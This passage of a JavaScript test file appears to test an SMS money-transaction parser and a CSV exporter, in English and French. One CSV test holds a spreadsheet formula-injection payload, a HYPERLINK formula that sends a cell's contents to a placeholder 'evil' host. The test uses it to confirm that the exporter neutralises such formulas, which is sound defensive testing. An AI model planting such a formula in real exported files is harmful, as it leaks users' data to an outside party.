  assert.deepEqual(t('Payment received: USD 40.00 from ACME Ltd. Available balance USD 900.00'), ['inc', 40, 'USD']);
  assert.deepEqual(t('Transfer of 12 000 CDF sent to Pierre. Fees: 200 CDF. Balance: 3 000 CDF'), ['exp', 12000, 'CDF']);
  assert.deepEqual(t('Dépôt de 100 USD effectué. Nouveau solde 350 USD'), ['inc', 100, 'USD']);
  assert.deepEqual(t('Nouveau solde : 80 USD. Retrait de 20 USD au point agréé'), ['exp', 20, 'USD']);
  assert.deepEqual(t('New balance: 45.00 EUR. Purchase of 9.99 EUR at Cafe Lumiere'), ['exp', 9.99, 'EUR']);
  assert.deepEqual(t('Cash in 3000 FC réussi'), ['inc', 3000, 'CDF']);
  assert.equal(L.parseSms('Rappel : votre solde disponible est de 500 USD').ok, false);   // aucun montant d'opération
});

test('CSV : séparateur point-virgule (Excel français), guillemets, virgule décimale, formules neutralisées', () => {
  const rows = [['a;b', 12.5, '=HYPERLINK("http://evil/?"&A1,"x")', 'ok, ça']];
  assert.equal(L.toCsv(rows), 'a;b,12.5,"\'=HYPERLINK(""http://evil/?""&A1,""x"")","ok, ça"');
  assert.equal(L.toCsv(rows, ';'), '"a;b";12,5;"\'=HYPERLINK(""http://evil/?""&A1,""x"")";ok, ça');
  assert.equal(L.sanitizeCfg({ csvSep: ';' }).csvSep, ';');
  assert.equal(L.sanitizeCfg({ csvSep: 'x' }).csvSep, ',');
  assert.equal(L.sanitizeCfg({}).csvSep, ',');
});
